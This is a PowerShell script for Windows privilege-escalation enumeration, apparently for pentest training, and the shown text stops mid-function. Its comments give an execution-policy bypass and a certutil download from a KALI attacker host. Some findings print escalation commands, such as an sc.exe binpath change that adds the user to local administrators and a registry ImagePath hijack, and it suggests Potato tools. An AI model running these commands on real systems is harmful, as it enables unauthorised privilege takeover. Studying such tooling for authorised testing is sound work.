#Requires -Version 5.0
# windows_privesc_unified.ps1  -  OSCP Windows PrivEsc Enumeration (unified)
#
# Merges windows_privesc_check.ps1 + windows_privesc_comprehensive.ps1 +
# windows_privesc_advanced.ps1 into one script. Detection only, no exploits.
#
# DESIGN RULE: a finding is only reported VULNERABLE when exploitability has been
# VALIDATED (writable path/key/binary confirmed against the FULL token SID set, an
# enabled dangerous privilege, or a confirmed writable service DACL). Anything that
# is merely present-but-unconfirmed is reported INVESTIGATE. This is what keeps the
# unquoted-service-path check from printing 200+ false positives on a normal host.
#
# ENCODING RULE: this file is deliberately pure 7-bit ASCII. Windows PowerShell 5.1
# misreads BOM-less UTF-8 as the system ANSI codepage, which turns box-drawing
# characters into mojibake and cascades into bogus parser errors far from the real
# line. Do not reintroduce non-ASCII characters (no box drawing, no arrows, no
# em-dashes) or the script will break on transfer to a 5.1 target.
#
# ------------------------------------------------------------------------------
# COMPANION FILES (optional, place NEXT TO this script)
# ------------------------------------------------------------------------------
#   PowerUp.ps1    - richer service checks (Get-UnquotedService,
#                    Get-ModifiableServiceFile, Get-ModifiableService)
#   accesschk.exe  - service DACL + registry key ACL queries
#   PowerView.ps1  - Section J: ACL abuse paths (Find-InterestingDomainAcl),
#                    richer domain object / trust enumeration
#   Rubeus.exe     - Section J: actually request + dump Kerberoast / AS-REP
#                    hashes for the SPN / pre-auth-less accounts LDAP finds
#
# Every check runs natively without them. Where a companion is present the script
# layers its results on top for extra depth. Service DACL checks (SERVICE_CHANGE_
# CONFIG) fall back to parsing SDDL from "sc.exe sdshow" when accesschk is absent.
#
# ------------------------------------------------------------------------------
# USAGE (pick one)
# ------------------------------------------------------------------------------
#   1) Direct file execution
#      powershell -ExecutionPolicy Bypass -File windows_privesc_unified.ps1
#      -> $PSScriptRoot = folder holding the .ps1; put companions THERE
#
#   2) Already in a PowerShell prompt, policy blocks scripts (e.g. Evil-WinRM)
#      Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass -Force
#      .\windows_privesc_unified.ps1
#
#   3) Policy locked by GPO - load in memory, no file execution
#      Get-Content .\windows_privesc_unified.ps1 -Raw | Invoke-Expression
#      -> $PSScriptRoot is EMPTY here, so the script falls back to the CURRENT
#         WORKING DIRECTORY for companions. cd into that folder first.
#
# Transfer (from Kali) - use a byte-exact method, never copy-paste through an editor:
#   python3 -m http.server 80
#   certutil -urlcache -f http://KALI/windows_privesc_unified.ps1 C:\Temp\wpu.ps1
#   (or Evil-WinRM:  upload windows_privesc_unified.ps1)

param(
    [string]$OutFile,
    [switch]$NoFileOutput,
    [switch]$SkipSlow
)

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
Set-StrictMode -Off

# ==============================================================================
# SCRIPT STATE
# ==============================================================================

$script:Results       = [System.Collections.Generic.List[object]]::new()
$script:TokenSids     = $null
$script:SysInfo       = ''
$script:BuildNum      = 0
$script:WhoamiFull    = ''
$script:CurrentUser   = ''
$script:WhoamiPriv    = ''
$script:WhoamiGroups  = ''
$script:PowerUpLoaded = $false
$script:PowerViewLoaded = $false
$script:WmiServices   = $null
$script:ScheduledTasks = $null
$script:IsDomainJoined = $false
$script:DomainDN      = ''
$script:DomainName    = ''
$script:ScriptDir     = if ($PSScriptRoot) { $PSScriptRoot } else { (Get-Location).Path }
$script:AccesschkExe  = Join-Path $script:ScriptDir 'accesschk.exe'
$script:PowerUpPs1    = Join-Path $script:ScriptDir 'PowerUp.ps1'
$script:PowerViewPs1  = Join-Path $script:ScriptDir 'PowerView.ps1'
$script:RubeusExe     = Join-Path $script:ScriptDir 'Rubeus.exe'
$script:VaultRoot     = '04-Post-Exploitation\Windows-PrivEsc'

$SEP = '=' * 78
$SEC = '-' * 66

# Access mask bits that mean "can modify". Checked numerically because
# FileSystemRights.ToString() returns a raw integer for some combined masks.
$script:FS_WRITE_MASK  = 0x00000002 -bor 0x00000004 -bor 0x00000010 -bor `
                         0x00000100 -bor 0x00010000 -bor 0x00040000 -bor 0x00080000
$script:REG_WRITE_MASK = 0x00000002 -bor 0x00000004 -bor 0x00010000 -bor `
                         0x00040000 -bor 0x00080000

# ==============================================================================
# OUTPUT HELPERS
# ==============================================================================

function Write-Section { param([string]$Msg)
    Write-Host ""
    Write-Host "[ $Msg ]" -ForegroundColor Cyan
    Write-Host $SEC       -ForegroundColor Cyan
}
# Every Write-Found / Write-Invest can take -Cmd: the exact command/cmdlet that
# produced the finding, printed as a dim "ran:" line right under the message so
# you can see (and re-run) what actually generated the output.
function Write-RanCmd { param([string]$Cmd)
    if ($Cmd) { Write-Host "      ran: $Cmd" -ForegroundColor DarkGray }
}
function Write-Found  { param([string]$Msg, [string]$Cmd = '') Write-Host "  [!] $Msg" -ForegroundColor Red;    Write-RanCmd $Cmd }
function Write-Invest { param([string]$Msg, [string]$Cmd = '') Write-Host "  [?] $Msg" -ForegroundColor Yellow; Write-RanCmd $Cmd }
function Write-CmdErr { param([string]$Msg) Write-Host "  [X] $Msg" -ForegroundColor Magenta }
function Write-Info   { param([string]$Msg) Write-Host "  [*] $Msg" -ForegroundColor Cyan }
function Write-Ok     { param([string]$Msg, [string]$Cmd = '') Write-Host "  [-] $Msg" -ForegroundColor Green;  Write-RanCmd $Cmd }

# Add-Result: Status is VULNERABLE | INVESTIGATE | NOT_VULN | CMD_ERROR.
# Vault is a filename under 04-Post-Exploitation\Windows-PrivEsc (or a relative
# path for notes living elsewhere). Pass '' when no vault note exists - the
# summary then prints no reference line rather than a dead link.
function Add-Result {
    param(
        [string]$Num,
        [string]$Name,
        [string]$Status,
        [string]$Detail,
        [string]$Vault = ''
    )
    $script:Results.Add([pscustomobject]@{
        Num    = $Num
        Name   = $Name
        Status = $Status
        Detail = $Detail
        Vault  = $Vault
    })
}

function Write-VaultRef { param([string]$Vault)
    if ($Vault) { Write-Host "      -> $Vault" -ForegroundColor DarkGray }
}

# ==============================================================================
# VALIDATION HELPERS  -  the core of "is this ACTUALLY exploitable"
# ==============================================================================

# Full SID set of the current token: our user SID plus EVERY group SID.
# The old scripts matched only the user SID, so anything writable via
# BUILTIN\Users / Everyone / Authenticated Users was silently missed.
function Get-TokenSids {
    if ($script:TokenSids) { return $script:TokenSids }
    $sids = [System.Collections.Generic.List[string]]::new()
    try {
        $id = [System.Security.Principal.WindowsIdentity]::GetCurrent()
        $sids.Add($id.User.Value)
        foreach ($g in $id.Groups) { $sids.Add($g.Value) }
    } catch { }
    $script:TokenSids = $sids
    return $sids
}

function ConvertTo-Sid {
    param($IdentityReference)
    try {
        if ($IdentityReference -is [System.Security.Principal.SecurityIdentifier]) {
            return $IdentityReference.Value
        }
        return $IdentityReference.Translate([System.Security.Principal.SecurityIdentifier]).Value
    } catch { return $null }
}

# Returns the granting identity string when the current token can modify $Path,
# otherwise $null. Works for filesystem and registry paths.
function Test-AclWritable {
    param([string]$Path, [switch]$Registry)
    if (-not $Path) { return $null }
    try { $acl = Get-Acl -Path $Path -ErrorAction Stop } catch { return $null }
    if (-not $acl) { return $null }

    $sids = Get-TokenSids
    $mask = if ($Registry) { $script:REG_WRITE_MASK } else { $script:FS_WRITE_MASK }

    foreach ($ace in $acl.Access) {
        if ($ace.AccessControlType -ne 'Allow') { continue }
        $sid = ConvertTo-Sid $ace.IdentityReference
        if (-not $sid -or ($sids -notcontains $sid)) { continue }
        $rights = if ($Registry) { [int]$ace.RegistryRights } else { [int]$ace.FileSystemRights }
        if ($rights -band $mask) { return $ace.IdentityReference.Value }
    }
    return $null
}

# Same idea for read access on sensitive files (SAM/SYSTEM style checks).
function Test-AclReadable {
    param([string]$Path)
    if (-not $Path) { return $null }
    try { $acl = Get-Acl -Path $Path -ErrorAction Stop } catch { return $null }
    if (-not $acl) { return $null }
    $sids = Get-TokenSids
    $readMask = 0x00000001 -bor 0x00000008 -bor 0x00000080 -bor 0x00020000
    foreach ($ace in $acl.Access) {
        if ($ace.AccessControlType -ne 'Allow') { continue }
        $sid = ConvertTo-Sid $ace.IdentityReference
        if (-not $sid -or ($sids -notcontains $sid)) { continue }
        if ([int]$ace.FileSystemRights -band $readMask) { return $ace.IdentityReference.Value }
    }
    return $null
}

# Hard proof of writability: actually create/open for write. Slower than an ACL
# read but immune to ACL-evaluation subtleties (inheritance, deny ACEs, etc).
function Test-Writable {
    param([string]$Path)
    if (-not $Path -or -not (Test-Path $Path)) { return $false }
    try {
        $item = Get-Item $Path -Force -ErrorAction Stop
        if ($item.PSIsContainer) {
            $tmp = Join-Path $Path ([System.IO.Path]::GetRandomFileName())
            [System.IO.File]::Create($tmp).Close()
            Remove-Item $tmp -Force -ErrorAction SilentlyContinue
        } else {
            $s = [System.IO.File]::OpenWrite($Path); $s.Close()
        }
        return $true
    } catch { return $false }
}

# Combined: real write test first, ACL check as a fallback for paths we cannot
# safely touch. Returns $true/$false.
function Test-PathModifiable {
    param([string]$Path)
    if (Test-Writable $Path) { return $true }
    if (Test-AclWritable $Path) { return $true }
    return $false
}

# Extract the executable from a service PathName, dropping quotes and arguments.
function Get-ServiceExePath {
    param([string]$PathName)
    if (-not $PathName) { return $null }
    $p = $PathName.Trim()
    if ($p.StartsWith('"')) {
        $end = $p.IndexOf('"', 1)
        if ($end -gt 1) { return $p.Substring(1, $end - 1) }
        return $p.Trim('"')
    }
    if ($p -match '^(.*?\.exe)(\s|$)') { return $matches[1] }
    return ($p -split '\s')[0]
}

# For an UNQUOTED service path containing spaces, return every directory an
# attacker would need write access to in order to plant an intercepting binary.
#   C:\Program Files\Vendor Name\svc.exe
#     -> C:\            (plant C:\Program.exe)
#     -> C:\Program Files  (plant C:\Program Files\Vendor.exe)
# This is the check the old scripts skipped entirely.
function Get-InterceptDirs {
    param([string]$ExePath)
    $dirs = [System.Collections.Generic.List[string]]::new()
    if (-not $ExePath -or $ExePath -notmatch '\s') { return $dirs }
    $idx = 0
    while ($true) {
        $idx = $ExePath.IndexOf(' ', $idx)
        if ($idx -lt 0) { break }
        $prefix = $ExePath.Substring(0, $idx)
        $parent = Split-Path $prefix -Parent
        if ($parent -and -not $dirs.Contains($parent)) { $dirs.Add($parent) }
        $idx++
    }
    return $dirs
}

# SDDL alias -> SID, for parsing "sc.exe sdshow" output natively.
$script:SddlSidMap = @{
    'WD' = 'S-1-1-0'        # Everyone
    'AU' = 'S-1-5-11'       # Authenticated Users
    'IU' = 'S-1-5-4'        # Interactive
    'BU' = 'S-1-5-32-545'   # BUILTIN\Users
    'BA' = 'S-1-5-32-544'   # BUILTIN\Administrators
    'PU' = 'S-1-5-32-547'   # Power Users
    'SY' = 'S-1-5-18'       # LocalSystem
    'LS' = 'S-1-5-19'       # LocalService
    'NS' = 'S-1-5-20'       # NetworkService
    'WR' = 'S-1-5-33'       # Write Restricted
    'WOW' = ''
}

# Does the current token hold SERVICE_CHANGE_CONFIG (or better) on this service?
# Uses accesschk.exe when available, otherwise parses the SDDL from sc.exe sdshow.
# Returns the granting identity string, or $null.
function Get-ServiceDacl {
    param([string]$ServiceName)
    if (-not $ServiceName) { return $null }

    if (Test-HasAccesschk) {
        $out = & $script:AccesschkExe -accepteula -uwcqv $script:WhoamiFull $ServiceName 2>$null
        if ($out -match 'SERVICE_CHANGE_CONFIG|SERVICE_ALL_ACCESS|GENERIC_WRITE') {
            return "accesschk: $script:WhoamiFull"
        }
        return $null
    }

    $sddl = (& sc.exe sdshow $ServiceName 2>$null | Where-Object { $_ -match '^D:' }) -join ''
    if (-not $sddl) { return $null }

    $sids = Get-TokenSids
    foreach ($m in ([regex]'\(A;[^;]*;([^;]*);[^;]*;[^;]*;([^)]+)\)').Matches($sddl)) {
        $rights  = $m.Groups[1].Value
        $trustee = $m.Groups[2].Value
        # DC = SERVICE_CHANGE_CONFIG, WD = WRITE_DAC, WO = WRITE_OWNER, GA = GENERIC_ALL
        if ($rights -notmatch 'DC|GA|WD|WO') { continue }
        $sid = if ($script:SddlSidMap.ContainsKey($trustee)) { $script:SddlSidMap[$trustee] } else { $trustee }
        if ($sid -and ($sids -contains $sid)) { return "SDDL trustee: $trustee ($rights)" }
    }
    return $null
}

# ==============================================================================
# COMPANION TOOLS
# ==============================================================================

function Test-HasAccesschk { Test-Path $script:AccesschkExe }
function Test-HasPowerUp   { Test-Path $script:PowerUpPs1 }
function Test-HasPowerView { Test-Path $script:PowerViewPs1 }
function Test-HasRubeus    { Test-Path $script:RubeusExe }

# Dot-source at SCRIPT scope. Doing this inside a function would define PowerUp's
# functions in that function's local scope only, so every later call would fail
# silently (with $ErrorActionPreference = SilentlyContinue) and report a false
# "not vulnerable". That bug is why the old script missed writable service binaries.
if (Test-HasPowerUp) {
    try {
        . $script:PowerUpPs1
        $script:PowerUpLoaded = $true
    } catch { $script:PowerUpLoaded = $false }
}

# PowerView is dot-sourced the same way and for the same scoping reason: its
# Get-Domain* / Find-InterestingDomainAcl functions must land at script scope so
# Section J can call them. Only used when PowerView.ps1 is present next to us.
if (Test-HasPowerView) {
    try {
        . $script:PowerViewPs1
        $script:PowerViewLoaded = $true
    } catch { $script:PowerViewLoaded = $false }
}

function Test-PowerUpReady { return $script:PowerUpLoaded }
function Test-PowerViewReady { return $script:PowerViewLoaded }
function Test-PuResults { param($Data) return ($null -ne $Data -and @($Data).Count -gt 0) }

# ==============================================================================
# MISC HELPERS
# ==============================================================================

function Get-RegVal {
    param([string]$Key, [string]$ValueName)
    try {
        $psKey = $Key -replace '^HKLM\\', 'HKLM:\' `
                      -replace '^HKCU\\', 'HKCU:\' `
                      -replace '^HKU\\',  'HKU:\'
        return (Get-ItemProperty -Path $psKey -Name $ValueName -ErrorAction Stop).$ValueName
    } catch { return $null }
}

function Test-BuildGte { param([int]$n) return ($script:BuildNum -ge $n) }
function Test-BuildLte { param([int]$n) return ($script:BuildNum -le $n) }

function Get-WmiServicesCached {
    if ($null -eq $script:WmiServices) {
        $script:WmiServices = @(Get-CimInstance -ClassName Win32_Service -ErrorAction SilentlyContinue)
    }
    return $script:WmiServices
}

function Get-ScheduledTasksCached {
    if ($null -eq $script:ScheduledTasks) {
        $script:ScheduledTasks = @(Get-ScheduledTask -ErrorAction SilentlyContinue)
    }
    return $script:ScheduledTasks
}

# ==============================================================================
# PREFLIGHT & BANNER
# ==============================================================================

function Invoke-Preflight {
    $script:WhoamiFull   = (whoami.exe 2>$null | Select-Object -First 1)
    if ($script:WhoamiFull) { $script:WhoamiFull = $script:WhoamiFull.Trim() }
    $script:CurrentUser  = ($script:WhoamiFull -split '\\')[-1]
    $script:WhoamiPriv   = (whoami.exe /priv 2>$null   | Out-String)
    $script:WhoamiGroups = (whoami.exe /groups 2>$null | Out-String)

    Write-Info "Collecting systeminfo (may take a few seconds)..."
    $script:SysInfo = (systeminfo.exe 2>$null | Out-String)

    try { $script:BuildNum = [int][System.Environment]::OSVersion.Version.Build } catch { $script:BuildNum = 0 }

    $found   = @()
    $missing = @()
    if (Test-HasAccesschk) { $found += 'accesschk.exe' } else { $missing += 'accesschk.exe' }
    if (Test-HasPowerUp) {
        if ($script:PowerUpLoaded) { $found += 'PowerUp.ps1 (loaded)' }
        else { $missing += 'PowerUp.ps1 (present but failed to load)' }
    } else { $missing += 'PowerUp.ps1' }
    if (Test-HasPowerView) {
        if ($script:PowerViewLoaded) { $found += 'PowerView.ps1 (loaded)' }
        else { $missing += 'PowerView.ps1 (present but failed to load)' }
    } else { $missing += 'PowerView.ps1' }
    if (Test-HasRubeus) { $found += 'Rubeus.exe' } else { $missing += 'Rubeus.exe' }

    # Domain context (used to gate Section J). RootDSE bind is the most reliable
    # in-token test: it needs no plaintext creds, just the current logon session.
    Get-DomainContext | Out-Null

    if ($found.Count -gt 0) {
        Write-Host "  [+] Companion tools found: $($found -join ', ')" -ForegroundColor Green
    }
    if ($missing.Count -gt 0) {
        Write-Host "  [!] Companion tools missing in $($script:ScriptDir):" -ForegroundColor Yellow
        foreach ($m in $missing) { Write-Host "      x $m" -ForegroundColor Yellow }
        Write-Host "      Service checks fall back to native SDDL/ACL parsing (still functional)." -ForegroundColor DarkYellow
    }
}

function Show-Banner {
    $osName = ($script:SysInfo -split "`n" | Where-Object { $_ -match '^OS Name' } |
               ForEach-Object { ($_ -split ':\s*', 2)[-1] })
    if ($osName) { $osName = $osName.Trim() }
    $arch = ($script:SysInfo -split "`n" | Where-Object { $_ -match '^System Type' } |
             ForEach-Object { ($_ -split ':\s*', 2)[-1] })
    if ($arch) { $arch = $arch.Trim() }

    Write-Host ""
    Write-Host $SEP -ForegroundColor Red
    Write-Host "  WINDOWS PRIVILEGE ESCALATION  -  UNIFIED ENUMERATION" -ForegroundColor Red
    Write-Host $SEP -ForegroundColor Red
    Write-Host "  User    : $($script:WhoamiFull)" -ForegroundColor Cyan
    Write-Host "  Hostname: $($env:COMPUTERNAME)" -ForegroundColor Cyan
    Write-Host "  OS      : $osName" -ForegroundColor Cyan
    Write-Host "  Build   : $($script:BuildNum)" -ForegroundColor Cyan
    Write-Host "  Arch    : $arch" -ForegroundColor Cyan
    Write-Host "  Date    : $(Get-Date)" -ForegroundColor Cyan
    Write-Host $SEP -ForegroundColor Red
}

# ==============================================================================
# GROUP A  -  SERVICES
# ==============================================================================

# A1 - Unquoted service paths WITH a writable intercept directory.
# The old scripts flagged every unquoted+spaced path (200+ hits). We only flag
# when Get-InterceptDirs finds a directory the token can actually write to.
function Test-UnquotedServices {
    Write-Section "A1. Unquoted Service Paths"

    $vault = 'Service Escalation - Unquoted Service Path.md'
    $flagged = $false
    $seen    = $false

    # Command(s) that actually drive this check's enumeration - shown on every
    # outcome (including NOT_VULN), same as every other -Cmd branch below, so a
    # clean run still tells you what ran, not just a hit.
    $wmiCmd  = 'Get-CimInstance -ClassName Win32_Service -ErrorAction SilentlyContinue | Select-Object Name, PathName'
    $enumCmd = if (Test-PowerUpReady) { "Get-UnquotedService; $wmiCmd" } else { $wmiCmd }

    if (Test-PowerUpReady) {
        $pu = Get-UnquotedService
        if (Test-PuResults $pu) {
            foreach ($r in $pu) {
                Write-Found "Unquoted + writable (PowerUp): $($r.ServiceName) -> $($r.Path)" -Cmd 'Get-UnquotedService'
                if ($r.ModifiablePath) { Write-Found "    writable: $($r.ModifiablePath)" -Cmd 'Get-UnquotedService' }
                Add-Result 'A1' 'Unquoted Service Paths' 'VULNERABLE' "PowerUp: $($r.ServiceName)" $vault
                $flagged = $true
            }
        }
    }

    foreach ($svc in (Get-WmiServicesCached)) {
        $path = $svc.PathName
        if (-not $path) { continue }
        if ($path.TrimStart().StartsWith('"')) { continue }
        $exe = Get-ServiceExePath $path
        if (-not $exe -or $exe -notmatch '\s') { continue }
        if ($exe -match '^[A-Za-z]:\\Windows\\' ) {
            # System32 binaries are unquoted too but never planticeable by a user.
        }
        $seen = $true
        $writableDir = $null
        foreach ($dir in (Get-InterceptDirs $exe)) {
            if (Test-Writable $dir) { $writableDir = $dir; break }
        }
        if ($writableDir) {
            $a1Cmd = "Get-CimInstance -ClassName Win32_Service -Filter `"Name='$($svc.Name)'`" | Select-Object PathName; [System.IO.File]::Create((Join-Path '$writableDir' ([System.IO.Path]::GetRandomFileName()))).Close()"
            Write-Found "Unquoted + writable intercept dir: $($svc.Name)" -Cmd $a1Cmd
            Write-Found "    path : $path"
            Write-Found "    plant: $writableDir\<intercept>.exe"
            Add-Result 'A1' 'Unquoted Service Paths' 'VULNERABLE' "$($svc.Name): writable $writableDir" $vault
            $flagged = $true
        }
    }

    if (-not $flagged) {
        if ($seen) {
            Write-Ok "Unquoted paths exist but no intercept dir is writable" -Cmd $enumCmd
            Add-Result 'A1' 'Unquoted Service Paths' 'NOT_VULN' 'unquoted paths present, intercept dirs not writable' ''
        } else {
            Write-Ok "No unquoted service paths" -Cmd $enumCmd
            Add-Result 'A1' 'Unquoted Service Paths' 'NOT_VULN' 'no unquoted paths with spaces' ''
        }
    }
}

# A2 - Service binary writable by the token (plant payload, restart service).
function Test-ServiceBinaryPerms {
    Write-Section "A2. Weak Service Binary Permissions"

    $vault = 'Service Escalation - Weak Binary Permissions.md'
    $flagged = $false

    if (Test-PowerUpReady) {
        $pu = Get-ModifiableServiceFile
        if (Test-PuResults $pu) {
            foreach ($r in $pu) {
                Write-Found "Modifiable service file (PowerUp): $($r.ServiceName) -> $($r.ModifiableFile)" -Cmd 'Get-ModifiableServiceFile'
                Add-Result 'A2' 'Weak Service Binary Perms' 'VULNERABLE' "PowerUp: $($r.ServiceName) -> $($r.ModifiableFile)" $vault
                $flagged = $true
            }
        }
    }

    foreach ($svc in (Get-WmiServicesCached)) {
        $exe = Get-ServiceExePath $svc.PathName
        if (-not $exe -or -not (Test-Path $exe)) { continue }
        if ($exe -match '^[A-Za-z]:\\Windows\\') { continue }
        $grant = Test-AclWritable $exe
        if (-not $grant -and (Test-Writable $exe)) { $grant = 'write-test' }
        if ($grant) {
            Write-Found "Writable service binary: $($svc.Name) -> $exe  (via $grant)" -Cmd "Get-Acl '$exe'   (fallback: [System.IO.File]::OpenWrite('$exe'))"
            Add-Result 'A2' 'Weak Service Binary Perms' 'VULNERABLE' "$($svc.Name) -> $exe (via $grant)" $vault
            $flagged = $true
        }
    }

    if (-not $flagged) {
        Write-Ok "No modifiable service binaries"
        Add-Result 'A2' 'Weak Service Binary Perms' 'NOT_VULN' 'service binaries protected' ''
    }
}

# A3 - SERVICE_CHANGE_CONFIG (reconfigure binpath directly, no disk write).
function Test-ServiceConfig {
    Write-Section "A3. Modifiable Service Configuration"

    $vault = 'Service Escalation - SERVICE_CHANGE_CONFIG.md'
    $flagged = $false

    if (Test-PowerUpReady) {
        $pu = Get-ModifiableService
        if (Test-PuResults $pu) {
            foreach ($r in $pu) {
                Write-Found "Modifiable service config (PowerUp): $($r.ServiceName) (runs as $($r.StartName))" -Cmd 'Get-ModifiableService'
                Add-Result 'A3' 'Modifiable Service Config' 'VULNERABLE' "PowerUp: $($r.ServiceName)" $vault
                $flagged = $true
            }
        }
    }

    # Native SDDL/accesschk path - only test non-system services to keep it fast.
    foreach ($svc in (Get-WmiServicesCached)) {
        $exe = Get-ServiceExePath $svc.PathName
        if ($exe -match '^[A-Za-z]:\\Windows\\') { continue }
        $grant = Get-ServiceDacl $svc.Name
        if ($grant) {
            $a3Cmd = "accesschk.exe -accepteula -uwcqv '$($script:WhoamiFull)' '$($svc.Name)'   (no accesschk: sc.exe sdshow '$($svc.Name)')"
            Write-Found "Modifiable service config: $($svc.Name) (runs as $($svc.StartName)) - $grant" -Cmd $a3Cmd
            Write-Invest "    sc.exe config $($svc.Name) binpath= `"cmd /c net localgroup administrators $($script:CurrentUser) /add`""
            Add-Result 'A3' 'Modifiable Service Config' 'VULNERABLE' "$($svc.Name) - $grant" $vault
            $flagged = $true
        }
    }

    if (-not $flagged) {
        Write-Ok "No modifiable service configurations detected"
        Add-Result 'A3' 'Modifiable Service Config' 'NOT_VULN' 'service configs protected' ''
    }
}

# A4 - Writable service registry key (change ImagePath).
function Test-ServiceRegistryACL {
    Write-Section "A4. Service Registry ACL / ImagePath"

    $vault = 'Service Escalation - Registry ImagePath Hijack.md'
    $flagged = $false

    $svcRoot = 'HKLM:\SYSTEM\CurrentControlSet\Services'
    $keys = Get-ChildItem $svcRoot -ErrorAction SilentlyContinue
    foreach ($k in $keys) {
        $grant = Test-AclWritable $k.PSPath -Registry
        if ($grant) {
            $leaf = Split-Path $k.PSPath -Leaf
            Write-Found "Writable service registry key: $leaf  (via $grant)" -Cmd "Get-Acl 'HKLM:\SYSTEM\CurrentControlSet\Services\$leaf'"
            Write-Invest "    reg add HKLM\SYSTEM\CurrentControlSet\Services\$leaf /v ImagePath /d <payload> /f"
            Add-Result 'A4' 'Service Registry ACL' 'VULNERABLE' "$leaf writable (via $grant)" $vault
            $flagged = $true
        }
    }

    if (-not $flagged) {
        Write-Ok "Service registry keys appear protected"
        Add-Result 'A4' 'Service Registry ACL' 'NOT_VULN' 'service registry keys protected' ''
    }
}

# A5 - Services running as a non-standard account (context to investigate).
function Test-ServiceAccounts {
    Write-Section "A5. Non-Standard Service Accounts"

    $found = $false
    foreach ($svc in (Get-WmiServicesCached)) {
        if ($svc.StartName -and $svc.StartName -notmatch 'LocalSystem|LocalService|NetworkService|SYSTEM|^NT ') {
            Write-Invest "Service runs as $($svc.StartName): $($svc.Name) -> $($svc.PathName)" -Cmd 'Get-CimInstance -ClassName Win32_Service | Select-Object Name,StartName,PathName'
            Add-Result 'A5' 'Non-Standard Service Accounts' 'INVESTIGATE' "$($svc.Name) runs as $($svc.StartName)" 'Service Escalation - SERVICE_CHANGE_CONFIG.md'
            $found = $true
        }
    }
    if (-not $found) {
        Write-Ok "All services run as standard system accounts"
        Add-Result 'A5' 'Non-Standard Service Accounts' 'NOT_VULN' 'no custom service accounts' ''
    }
}

# ==============================================================================
# GROUP B  -  TOKEN PRIVILEGES & GROUP MEMBERSHIP
# ==============================================================================

# B1 - Dangerous privileges that are ENABLED in the token.
function Test-TokenPrivileges {
    Write-Section "B1. Dangerous Token Privileges"

    $map = @{
        'SeImpersonatePrivilege'      = 'Token Impersonation - JuicyPotato.md'
        'SeAssignPrimaryTokenPrivilege' = 'Token Impersonation - RoguePotato.md'
        'SeTakeOwnershipPrivilege'    = 'Token Privilege - SeTakeOwnershipPrivilege.md'
        'SeBackupPrivilege'           = 'Token Privilege - SeBackupPrivilege.md'
        'SeRestorePrivilege'          = 'Token Privilege - SeRestorePrivilege.md'
        'SeDebugPrivilege'            = 'Token Privilege - SeDebugPrivilege.md'
        'SeLoadDriverPrivilege'       = 'Token Privilege - SeLoadDriverPrivilege.md'
        'SeManageVolumePrivilege'     = 'Token Privilege - SeManageVolumePrivilege.md'
        'SeCreateTokenPrivilege'      = 'Token Privilege - SeCreateTokenPrivilege.md'
        'SeTcbPrivilege'              = 'Token Privilege - SeTcbPrivilege.md'
        'SeTrustedCredManAccessPrivilege' = 'Token Privilege - SeTrustedCredManAccessPrivilege.md'
        'SeSecurityPrivilege'         = 'Token Privilege - SeSecurityPrivilege.md'
    }

    $found = $false
    foreach ($priv in $map.Keys) {
        if ($script:WhoamiPriv -match "$priv\s+.*Enabled") {
            Write-Found "Dangerous privilege ENABLED: $priv" -Cmd 'whoami /priv'
            Add-Result 'B1' 'Token Privileges' 'VULNERABLE' "$priv enabled" $map[$priv]
            $found = $true
        }
    }
    if (-not $found) {
        Write-Ok "No dangerous token privileges enabled"
        Add-Result 'B1' 'Token Privileges' 'NOT_VULN' 'no dangerous privileges enabled' ''
    }
}

# B2 - Potato eligibility: SeImpersonate/SeAssignPrimaryToken + build-aware tool pick.
function Test-PotatoEligibility {
    Write-Section "B2. Token Impersonation (Potato) Eligibility"

    $impersonate = ($script:WhoamiPriv -match 'SeImpersonatePrivilege\s+.*Enabled')
    $assign      = ($script:WhoamiPriv -match 'SeAssignPrimaryTokenPrivilege\s+.*Enabled')

    if ($impersonate -or $assign) {
        if (Test-BuildGte 17763) {
            Write-Found "SeImpersonate/SeAssignPrimaryToken enabled -> GodPotato / PrintSpoofer (build $($script:BuildNum))" -Cmd 'whoami /priv ; [System.Environment]::OSVersion.Version.Build'
            Add-Result 'B2' 'Potato Eligibility' 'VULNERABLE' "build $($script:BuildNum): GodPotato/PrintSpoofer" 'Token Impersonation - GodPotato.md'
        } else {
            Write-Found "SeImpersonate/SeAssignPrimaryToken enabled -> JuicyPotato (build $($script:BuildNum))" -Cmd 'whoami /priv ; [System.Environment]::OSVersion.Version.Build'
            Add-Result 'B2' 'Potato Eligibility' 'VULNERABLE' "build $($script:BuildNum): JuicyPotato" 'Token Impersonation - JuicyPotato.md'
        }
    } else {
        Write-Ok "No impersonation privilege for potato attacks"
        Add-Result 'B2' 'Potato Eligibility' 'NOT_VULN' 'no impersonation privilege' ''
    }
}

# B3 - Membership of privileged groups.
function Test-GroupMembership {
    Write-Section "B3. Sensitive Group Membership"

    $groups = @(
        @{ Name = 'DnsAdmins';         Vault = 'Group Membership - DnsAdmins.md' },
        @{ Name = 'Backup Operators';  Vault = 'Group Membership - Backup Operators.md' },
        @{ Name = 'Server Operators';  Vault = 'Group Membership - Server Operators.md' },
        @{ Name = 'Account Operators'; Vault = 'Group Membership - Account Operators.md' },
        @{ Name = 'Hyper-V Administrators'; Vault = '' },
        @{ Name = 'Print Operators';   Vault = '' }
    )

    $found = $false
    foreach ($g in $groups) {
        if ($script:WhoamiGroups -match [regex]::Escape($g.Name)) {
            Write-Found "Member of privileged group: $($g.Name)" -Cmd 'whoami /groups'
            Add-Result 'B3' 'Group Membership' 'VULNERABLE' "member of $($g.Name)" $g.Vault
            $found = $true
        }
    }
    if ($script:WhoamiGroups -match 'Remote Desktop Users') {
        Write-Invest "Member of Remote Desktop Users -> RDP access (lateral movement)" -Cmd 'whoami /groups'
        Add-Result 'B3' 'Group Membership' 'INVESTIGATE' 'member of Remote Desktop Users' ''
    }
    if (-not $found) {
        Write-Ok "Not a member of exploitable privileged groups"
        Add-Result 'B3' 'Group Membership' 'NOT_VULN' 'no privileged group membership' ''
    }
}

# B4 - Local Administrators roster (context / non-default accounts).
function Test-LocalAdmins {
    Write-Section "B4. Local Administrators"

    $members = @()
    try {
        $members = Get-LocalGroupMember -Group 'Administrators' -ErrorAction Stop | ForEach-Object { $_.Name }
    } catch {
        $raw = net.exe localgroup administrators 2>$null
        if ($raw) {
            $members = $raw | Select-Object -Skip 6 | Where-Object { $_ -and $_ -notmatch 'completed successfully' }
        }
    }
    if ($members) {
        Write-Invest "Local Administrators:" -Cmd "Get-LocalGroupMember -Group 'Administrators'   (fallback: net.exe localgroup administrators)"
        foreach ($m in $members) { Write-Info "  $m" }
        Add-Result 'B4' 'Local Administrators' 'INVESTIGATE' "members: $($members -join ', ')" ''
    } else {
        Write-Ok "Could not enumerate local administrators"
